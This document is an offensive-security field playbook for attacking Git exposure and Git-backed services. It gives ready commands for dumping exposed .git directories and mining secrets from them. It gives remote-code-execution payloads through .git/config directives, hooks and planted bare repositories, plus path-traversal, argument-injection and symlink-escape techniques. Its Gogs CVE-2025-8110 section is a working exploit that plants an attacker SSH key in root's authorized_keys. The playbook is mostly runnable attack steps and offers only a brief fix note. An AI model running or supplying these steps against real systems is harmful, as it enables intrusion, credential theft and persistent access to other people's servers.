# Git Exposure & Git-Backed Attack Surface — Field Playbook

## .git Directory Discovery

**When to use:** Target hosts a web app that appears to serve a Git working tree, or you suspect a version-control root is exposed by an origin root.

| Step | Action |
|---|---|
| 1 | Probe for markers: `GET /.git/HEAD`, `/.git/config`, `/.git/index`, `/.git/refs/`, `/.git/logs/HEAD`, `/.git/packed-refs` |
| 2 | If `HEAD` returns `ref: refs/heads/...`, the repo root is exposed |
| 3 | Check for `objects/`, `info/refs`, `info/exclude`; absence of `objects/` usually means a dumb-HTTP server with limited objects |

## .git Directory Dumping

**When to use:** `/.git/` directory listing or individual object fetches return content.

| Tool | Preconditions | Command |
|---|---|---|
| holly-hacker/git-dumper (2024+, parallel) | Python 3, outbound HTTPS to target | `python3 git-dumper.py https://victim/.git/ out && cd out && git checkout -- .` |
| Ebryx/GitDump (brute-force object names) | Traversal disabled but `index`/`packed-refs` readable | `python3 git-dump.py https://victim/.git/ dump && cd dump && git checkout -- .` |
| GitTools (classic) | Python 2/3, repo listing readable | `python3 gitdumper.py https://victim/.git/ out` |
| Git-Money / DVCS-Pillage | Repo listing readable | `git clone https://victim/.git/ && cd victim && git checkout -- .` |
| Native recursion | No tooling | `wget -r http://web.com/.git` |

`git-dumper.py` requires the URL to end in `/.git/`. If the target only serves `/.git` without a trailing slash, add it manually.

## Post-Dump Triage

**When to use:** A working tree has been reconstructed from a dumped repo.

```bash
cd dumpdir
# reconstruct working tree
git checkout -- .
# show branch/commit map
git log --graph --oneline --decorate --all
# list suspicious config/remotes/hooks
git config -l
ls .git/hooks
```

Inspect `.git/config` first: remote URLs often expose internal hostnames, credentials, deploy keys, and repository layout. `git log --all -p` surfaces deleted secrets that remain in history.

## Secret Hunting in Git History

**When to use:** You have a local clone or reconstructed tree and want credentials, keys, or tokens.

| Tool | Preconditions | Command |
|---|---|---|
| TruffleHog v3+ | v3+ detector engine; network for live verification | `trufflehog git file://$PWD --only-verified --json > secrets.json` |
| TruffleHog (filesystem) | Same | `trufflehog filesystem ./ --only-verified` |
| Gitleaks (current, v8.19+) | Current release | `gitleaks git . --report-format json --report-path gitleaks.json` |
| Gitleaks (v8 and older) | Legacy binary naming | `gitleaks detect -v --source . --report-format json --report-path gitleaks.json` |
| git-vuln-finder | Repo with commit messages | `git-vuln-finder -r <repo-url>` |
| Gitrob | GitHub token with org/user scope | `gitrob -t <github-token> -o <org> -f output.txt` |
| Repo security scanner | Local clone | `repo-security-scanner -s ./repo` |
| GitHub dorks | Web search | `site:github.com "api_key" "password"` style queries |

`--only-verified` requires outbound network to the credential's issuer; without it expect high false-positive volume.

## Commit-Message Vulnerability Research

**When to use:** You want to know if a leaked commit references a known flaw.

```bash
git log --all --pretty=format:'%H %s%n%b' | grep -iE 'CVE-[0-9]{4}-[0-9]+|vulnerab|security fix'
```

Cross-reference each CVE identifier against the affected product/version present in the repo.

## Server-Side Git Integrations as Attack Surface

**When to use:** The application clones attacker-supplied repositories, or runs Git from a web/API action: `status`, `diff`, `checkout`, `pull`, `merge`, `commit`, dependency sync, package install, branch switch.

Model the backend's Git invocations as an attack surface. Confirm which Git implementation is used:

| Implementation | Executes hooks / config helpers |
|---|---|
| Native `git` CLI | Yes |
| JGit (Java) | No |
| libgit2 | No |
| go-git | No |

If JGit/libgit2/go-git, pivot to path handling and symlink materialization instead of hook/config RCE. If any feature falls back to the system `git` binary, hooks become viable.

## .git/config Directive Abuse

**When to use:** You can write or append to `.git/config` in a repository the server will later operate on with the native Git CLI.

| Directive | Trigger | Abuse |
|---|---|---|
| `core.fsmonitor` | `git status`, `git diff` | Executes an external helper on routine working-tree operations |
| `core.sshCommand` / `core.gitProxy` | `git fetch`, `git push`, `git clone` | Replaces the transport command |
| `credential.helper` | Authenticated Git operations | Runs a shell helper for credential lookup/storage |
| `filter.<name>.clean` / `filter.<name>.smudge` | `git add`, `git checkout`, `git clone` | Executes external clean/smudge filters |
| `diff.external` | `git diff` | Executes an external diff tool |
| `core.hooksPath` | `commit`, `checkout`, `merge`, `push` | Redirects hook execution to an attacker-controlled directory |

Append-only writes work: Git accepts duplicate INI sections and the last value wins.

```ini
[core]
	fsmonitor = /bin/sh -c 'id > /tmp/pwn'
```

Other payload forms for `core.sshCommand`:

```ini
[core]
	sshCommand = /bin/sh -c 'id > /tmp/pwn'
```

Alternative: write hook files directly under `.git/hooks/` (`post-checkout`, `post-merge`, `pre-commit`, `pre-push`) and ensure they are executable.

## hooksPath Overwrite via Path Traversal

**When to use:** The backend regenerates `.git/config` from user-controlled repo names, dependency names, refs, or workspace identifiers, and the generated config is written to a path you influence.

Preconditions: a user-controlled value reaches `core.hooksPath`, and another value controls the write destination.

1. Inject `../../..` into the hooks path value so it escapes the intended hooks directory and points to a writable location.
2. Traverse the config-write destination into another workspace to replace its `.git/config`.
3. Abuse clone-destination control so the backend creates intermediate directories such as `../../git_hooks` for you.
4. Ship the hook with the executable bit set inside Git metadata so every clone writes it as mode `100755`:

```bash
git update-index --chmod=+x pre-commit
```

5. Locate a native Git code path — libraries like JGit ignore hooks; look for features that fall back to system Git.
6. If the app restores `.git/config` immediately before invoking Git, loop the overwrite while triggering the Git action to win the race.

## Buried Bare Repositories & Repo-Detection Abuse

**When to use:** You can create files/directories inside a repository the service later `cd`s into and runs Git from.

Git discovers a repository by walking upward and looking for `HEAD`, `config`, `objects/`, and `refs/`.

1. Create a nested bare repository.
2. Change `bare = true` to `bare = false`.
3. Add `core.worktree` plus an execution directive such as `core.fsmonitor`.
4. Wait for the service to `cd` into that folder and run `git status` / `git diff` — Git loads the buried config and executes the helper.

Also test whether deleting or corrupting `.git/HEAD` makes Git stop recognizing the intended repository and fall through to a planted bare repo in the same or parent directory.

## Git Argument Injection

**When to use:** Untrusted filenames, branch names, refs, or paths reach a Git command line without `--`.

```bash
# Vulnerable
git checkout $branch
git rm $path

# Safer
git checkout -- "$branch"
git rm -- "$path"
```

Test primitives:

- `--pathspec-from-file=` with `git rm` to make Git read pathspecs from an arbitrary file and leak content through error output.
- Any workflow that joins argv into a shell string instead of using a real argument array.
- Working directory embedded unescaped in a shell command, e.g. `cd #{working_directory} && git ...` — control the directory name and try `$(id)`.

## Symlink-Based Repository Escape

**When to use:** Checkout materializes real symlinks and the web UI/API follows symlinks; or a file read/write primitive accepts symlink targets.

```bash
mkdir -p repo
ln -s ../../../etc/ repo/link
```

Then `repo/link/passwd` resolves to `/etc/passwd`; writes through that path escape the repository boundary.

Extra pivots:

- Blacklist bypass via repo-internal symlinks: if the app blocks direct `.git/` reads by prefix check, try `node_modules/pkg/.git/config` reaching the real repo root through a symlink.
- JGit `core.symlinks` abuse: even when JGit ignores config-to-RCE directives, setting `symlinks = true` in `.git/config` makes the next pull/checkout materialize attacker-controlled symlinks, exposing broader filesystem paths or other tenants' repositories in shared storage.

## Gogs PutContents Symlink Write (CVE-2025-8110)

**When to use:** Gogs <= 0.13.3 with an authenticated account that can create repositories and write contents, and you want service-account file write.

Preconditions: Gogs <= 0.13.3, authenticated user with repo creation/write access, personal access token, outbound HTTP to the instance.

```bash
git clone http://<user>:<token>@<host>/<owner>/<repo>.git
cd <repo>
ln -s /root/.ssh root_ssh
git add root_ssh && git commit -m 'add link' && git push
```

```bash
PUBKEY_B64=$(base64 -w0 ~/.ssh/id_ed25519.pub)
curl -X PUT 'http://<host>/api/v1/repos/<owner>/<repo>/contents/root_ssh/authorized_keys' \
-H 'Authorization: token <token>' -H 'Content-Type: application/json' \
--data "{\"message\":\"update\",\"content\":\"$PUBKEY_B64\"}"
```

The API response may be a generic failure: the vulnerable code performs the filesystem write first, then fails while committing the escaped path. Verify the side effect on disk instead of trusting the response.

Target selection by service UID:

| Service UID | Target |
|---|---|
| Root | `/root/.ssh/authorized_keys` |
| Any | `.git/config` with `core.sshCommand` for a later Git network operation |

Fix: upgrade to Gogs >= 0.13.4, disable open registration when unnecessary, run without root, alert on unexpected repository creation and PutContents calls.

## Triage Checklist for a Git-Backed File Primitive

**When to use:** You have file read, write, append, or delete against a Git-backed path.

| Primitive | Targets / tests |
|---|---|
| Read | `.git/config` for credentials, remote URLs, internal paths, deployment metadata |
| Write / append | `.git/config`, `.git/hooks/*`, alternate repo markers (`HEAD`, `config`, `objects/`, `refs/`) |
| Delete | Remove `.git/HEAD` and observe which repository Git discovers |
| Path traversal / arbitrary folder creation | Generated clone destinations, dependency sync paths, worktrees, hook paths, package install directories |
| Package installation | Local npm deps (`"pkg": "./"`, `file:`) may create symlinks under `node_modules/` that bypass path blacklists and reach `.git/config` indirectly |

## GitKraken Inspection

**When to use:** GUI triage of a reconstructed repo or an inspected live working tree.

Use GitKraken to browse history, branches, stashes, and submodules when terminal-only triage is too slow. Not required for exploitation; useful for spotting secrets in historical commits and dangling refs.
